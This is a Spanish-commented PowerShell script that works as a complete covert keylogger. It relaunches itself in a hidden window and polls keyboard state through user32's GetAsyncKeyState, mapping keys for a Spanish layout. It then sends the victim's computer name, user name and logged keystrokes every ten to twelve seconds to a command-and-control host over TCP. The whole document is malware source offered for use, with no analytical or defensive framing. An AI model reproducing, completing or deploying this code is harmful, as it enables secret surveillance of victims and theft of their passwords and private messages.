param($f=$false)
if(-not $f){
    $p=$PSCommandPath
    $a="-WindowStyle Hidden -File `"$p`" -f `$true"
    Start-Process "powershell.exe" -ArgumentList $a -WindowStyle Hidden
    exit
}

# --- CONFIGURACIÓN C2 ---
$C2_IP     = "IP"
$C2_PUERTO = PUERTO

# --- API TECLADO ---
$s = @'
[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vKey);
'@
$d = Add-Type -MemberDefinition $s -Name ("W"+(Get-Random)) -PassThru

# --- ENVÍO TCP ---
function EnviarC2($datos) {
    try {
        $socket = New-Object System.Net.Sockets.TcpClient
        $socket.Connect($C2_IP, $C2_PUERTO)
        $stream = $socket.GetStream()
        $writer = New-Object System.IO.StreamWriter($stream)
        $writer.WriteLine($datos)
        $writer.Flush()
        $stream.Close()
        $socket.Close()
        return $true
    } catch { return $false }
}

# --- MAPEO COMPLETO (Incluye Numpad y teclado ES) ---
function Get-Char {
    param([int]$code, [bool]$shift, [bool]$caps)
    
    # Especiales
    if ($code -eq 8)  { return "`b" }
    if ($code -eq 9)  { return "    " }
    if ($code -eq 13) { return "`n" }
    if ($code -eq 32) { return " " }

    # Letras A-Z (Mayúsculas/Minúsculas)
    if ($code -ge 65 -and $code -le 90) {
        $c = [char]$code
        if ($caps -xor $shift) { return [string]$c }
        else { return ([string]$c).ToLower() }
    }

    if ($code -ge 48 -and $code -le 57) {
        if ($shift) {
            $smap = @{48="=";49="!";50='`"';51="·";52="$";53="%";54="&";55="/";56="(";57=")"}
            return $smap[$code]
        }
        return [string][char]$code
    }

    if ($code -ge 96 -and $code -le 105) { return [string]($code - 96) }

    if ($code -eq 106) { return "*" }
    if ($code -eq 107) { return "+" }
    if ($code -eq 109) { return "-" }
    if ($code -eq 110) { return "." }
    if ($code -eq 111) { return "/" }

    switch ($code) {
        186 { if($shift){":"}else{";"} }
        187 { if($shift){"+"}else{"="} }
        188 { if($shift){"<"}else{","} }
        189 { if($shift){"_"}else{"-"} }
        190 { if($shift){">"}else{"."} }
        191 { if($shift){"?"}else{"/"} }
        192 { if($shift){"^"}else{"``"} }
        219 { if($shift){"*"}else{"+"} }
        220 { return [string][char]199 } # Ç
        221 { if($shift){ [string][char]161 }else{ [string][char]180 } } # ¡ y ´
        default { return $null }
    }
}

# --- VARIABLES ---
$Buffer   = New-Object System.Text.StringBuilder
$KeyState = @{}

# --- MENSAJE INICIAL ---
$MsgInicio = @"
===== NUEVA VÍCTIMA CONECTADA =====
PC: $env:COMPUTERNAME
Usuario: $env:USERNAME
Fecha: $(Get-Date)
"@
EnviarC2 $MsgInicio | Out-Null

# --- BUCLE PRINCIPAL ---
while($true) {
    try {
        $start = Get-Date
        # Intervalo de 10 a 12 segundos
        $t = Get-Random -Min 10 -Max 12

        while(((Get-Date)-$start).TotalSeconds -lt $t) {
            $caps  = [Console]::CapsLock
            $shift = (($d::GetAsyncKeyState(160) -band 0x8000) -ne 0) -or `
                     (($d::GetAsyncKeyState(161) -band 0x8000) -ne 0)

            for($k=1; $k -le 254; $k++) {
                # Ignorar teclas que no aportan texto
                if ($k -ge 112 -and $k -le 123) { continue }
                if ($k -ge 160 -and $k -le 165) { continue }
                if ($k -in 16,17,18,20,91,92,144,145) { continue }

                $current  = (($d::GetAsyncKeyState($k) -band 0x8000) -ne 0)
                $previous = $KeyState[$k]

                if ($current -and -not $previous) {
                    $c = Get-Char -code $k -shift $shift -caps $caps
                    if ($null -ne $c -and $c -ne "") {
                        if ($c -eq "`b") {
                            if ($Buffer.Length -gt 0) { [void]$Buffer.Remove($Buffer.Length - 1, 1) }
                        } else {
                            [void]$Buffer.Append($c)
                        }
                    }
                }
                $KeyState[$k] = $current
            }
            Start-Sleep -m 10
        }

        # --- ENVIAR ---
        if ($Buffer.Length -ge 5) {
            $txt = "===== Registro de Teclas =====`n" +
                   "Fecha: $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))`n" +
                   "----------------------------------------`n" +
                   $Buffer.ToString() +
                   "`n----------------------------------------`n=== Fin de registro ==="

            if (EnviarC2 $txt) {
                [void]$Buffer.Clear()
            }
        }
    } catch { Start-Sleep -Seconds 5 }
}
